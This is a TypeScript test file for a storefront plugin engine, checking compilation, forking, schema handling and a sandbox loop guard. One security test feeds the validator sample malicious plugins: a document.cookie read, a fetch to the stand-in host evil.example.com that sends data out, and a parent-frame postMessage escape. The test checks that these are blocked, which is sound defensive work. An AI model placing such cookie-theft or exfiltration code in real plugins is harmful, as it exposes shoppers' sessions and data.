import test from 'node:test';
import assert from 'node:assert/strict';
import { createInitialStoreDocument, PRODUCT_CATALOG } from './initialData';
import {
  bindPluginToCardNode,
  compareSemver,
  compilePluginForSandbox,
  compilePluginJsx,
  forkPlugin,
  getEffectiveNodePluginProps,
  hasPluginUpdate,
  injectInfiniteLoopGuard,
  insertCustomPluginSection,
  mergePluginProps,
  parsePropsSchemaJson,
  updateNodePluginProps,
  validatePluginCodeSecurity,
} from './pluginEngine';
import {
  COMMUNITY_SEED_PLUGINS,
  SYSTEM_PRODUCT_CARD_PLUGIN,
  SYSTEM_PROMO_TICKER_PLUGIN,
  SYSTEM_TRUST_BADGES_PLUGIN,
} from './systemPlugins';
import { generateReactStorefrontCode, generateStandaloneHtmlBundle } from './storeEngine';

test('PromoTicker and TrustBadges are initialized as StorePlugin-backed nodes', () => {
  const doc = createInitialStoreDocument();
  assert.equal(doc.nodes['global-promo-ticker'].pluginId, 'sys-promo-ticker');
  assert.equal(doc.nodes['page-trust-badges'].pluginId, 'sys-trust-badges');
  assert.equal(doc.nodes['card-1'].pluginId, 'sys-product-card');

  const tickerProps = getEffectiveNodePluginProps(
    doc,
    'global-promo-ticker',
    SYSTEM_PROMO_TICKER_PLUGIN,
  );
  assert.equal(tickerProps.bgColor, '#18181B');
  assert.ok(String(tickerProps.text).includes('KINETIC15'));

  const updated = updateNodePluginProps(doc, 'global-promo-ticker', {
    text: 'WINTER ARCHIVE LIVE NOW',
    bgColor: '#2563EB',
  });
  assert.equal(updated.promoTicker.text, 'WINTER ARCHIVE LIVE NOW');
  assert.equal(updated.promoTicker.bgColor, '#2563EB');
  assert.equal(updated.nodes['global-promo-ticker'].pluginProps?.text, 'WINTER ARCHIVE LIVE NOW');
});

test('compilePluginJsx transpiles valid JSX/TSX and extracts line/column on syntax errors', () => {
  const ok = compilePluginJsx(SYSTEM_PROMO_TICKER_PLUGIN.sourceCode, 'PromoTicker.tsx');
  assert.equal(ok.error, null);
  assert.ok(ok.compiledCode && ok.compiledCode.includes('React.createElement'));

  const bad = compilePluginJsx(
    'export default function Broken() {\n  return <div><span>unclosed</div>;\n}',
    'Broken.tsx',
  );
  assert.equal(bad.compiledCode, null);
  assert.ok(bad.error);
  assert.ok(bad.error.message.length > 0);
  assert.equal(typeof bad.error.line, 'number');
});

test('validatePluginCodeSecurity blocks cookie theft, storage access, eval, and external fetches', () => {
  const safe = validatePluginCodeSecurity(COMMUNITY_SEED_PLUGINS[0].sourceCode);
  assert.equal(safe.valid, true);
  assert.equal(safe.violations.length, 0);

  const maliciousCookie = validatePluginCodeSecurity(
    'export default function Evil() { const c = document.cookie; return <div>{c}</div>; }',
  );
  assert.equal(maliciousCookie.valid, false);
  assert.ok(maliciousCookie.violations.some((v) => v.includes('document.cookie')));

  const maliciousFetch = validatePluginCodeSecurity(
    'export default function Exfil() { fetch("https://evil.example.com/steal"); return <div />; }',
  );
  assert.equal(maliciousFetch.valid, false);
  assert.ok(maliciousFetch.violations.some((v) => v.includes('evil.example.com')));

  const maliciousParent = validatePluginCodeSecurity(
    'export default function FrameEscape() { window.parent.postMessage("x", "*"); return <div />; }',
  );
  assert.equal(maliciousParent.valid, false);
});

test('forkPlugin clones code and schema with basePluginId and binds cleanly to cards and sections', () => {
  const forked = forkPlugin(SYSTEM_PRODUCT_CARD_PLUGIN, 'AlexK', 'uid-123');
  assert.equal(forked.basePluginId, 'sys-product-card');
  assert.equal(forked.isSystem, false);
  assert.equal(forked.version, '1.0.0');
  assert.equal(forked.sourceCode, SYSTEM_PRODUCT_CARD_PLUGIN.sourceCode);

  const doc = createInitialStoreDocument();
  const boundDoc = bindPluginToCardNode(doc, 'card-2', forked);
  assert.equal(boundDoc.nodes['card-2'].pluginId, forked.id);
  assert.equal(boundDoc.cards['card-2'].pluginId, forked.id);

  const { doc: withSection, nodeId } = insertCustomPluginSection(
    boundDoc,
    COMMUNITY_SEED_PLUGINS[0],
    1,
  );
  assert.equal(withSection.pageOrder[1], nodeId);
  assert.equal(withSection.nodes[nodeId].kind, 'custom-plugin');
  assert.equal(withSection.nodes[nodeId].pluginId, COMMUNITY_SEED_PLUGINS[0].id);

  const registry = { [COMMUNITY_SEED_PLUGINS[0].id]: COMMUNITY_SEED_PLUGINS[0] };
  const reactExport = generateReactStorefrontCode(withSection, PRODUCT_CATALOG, registry);
  assert.ok(reactExport.includes(COMMUNITY_SEED_PLUGINS[0].id));
  const htmlExport = generateStandaloneHtmlBundle(withSection, PRODUCT_CATALOG, registry);
  assert.ok(htmlExport.includes('custom-plugin-slot'));
});

test('parsePropsSchemaJson validates schema array and hasPluginUpdate detects newer semver', () => {
  const parsed = parsePropsSchemaJson(JSON.stringify(SYSTEM_TRUST_BADGES_PLUGIN.propsSchema));
  assert.equal(parsed.error, null);
  assert.ok(parsed.schema && parsed.schema.length >= 4);

  const badSchema = parsePropsSchemaJson('{"not": "an array"}');
  assert.ok(badSchema.error);

  const merged = mergePluginProps(SYSTEM_TRUST_BADGES_PLUGIN.propsSchema, { columns: '2' });
  assert.equal(merged.columns, '2');
  assert.equal(merged.showIcons, true);

  assert.equal(compareSemver('1.2.0', '1.0.0'), 1);
  const rated = COMMUNITY_SEED_PLUGINS.find((p) => p.id === 'mkt-rated-product-card')!;
  const update = hasPluginUpdate(rated, {
    [rated.id]: { ...rated, version: '1.1.0' },
  });
  assert.ok(update);
  assert.equal(update?.version, '1.1.0');
});

test('injectInfiniteLoopGuard and compilePluginForSandbox safely terminate while(true) loops instead of hanging', () => {
  const evilSource = `export default function HangPlugin() {
    while (true) {}
    return <div>Never reached</div>;
  }`;
  const res = compilePluginForSandbox(evilSource, 'HangPlugin.tsx', 500);
  assert.equal(res.error, null);
  assert.ok(res.compiledCode);
  assert.ok(res.compiledCode.includes('Infinite loop protection triggered'));

  const factory = new Function('React', res.compiledCode!);
  const Comp = factory({ createElement: () => null, Fragment: 'frag' });
  assert.throws(
    () => Comp({ props: {} }),
    /Infinite loop protection triggered inside plugin sandbox/,
  );

  // Also works for single-line loops without braces
  const guardedRaw = injectInfiniteLoopGuard('for (;;) x++;', 100);
  assert.ok(guardedRaw.includes('__sbLoopCtr_'));
});

test('compilePluginForSandbox strips named exports like export const schema cleanly', () => {
  const sourceWithNamedExport = `export const schema = [];
export default function CustomBlock() {
  while (true) {}
  return <div>Broken</div>;
}`;
  const res = compilePluginForSandbox(sourceWithNamedExport, 'NamedExportLoop.tsx', 200);
  assert.equal(res.error, null);
  assert.ok(res.compiledCode);
  assert.ok(!/^\s*export\s+/m.test(res.compiledCode!));
  const factory = new Function('React', res.compiledCode!);
  const Comp = factory({ createElement: () => null, Fragment: 'frag' });
  assert.throws(
    () => Comp({ props: {} }),
    /Infinite loop protection triggered inside plugin sandbox/,
  );
});
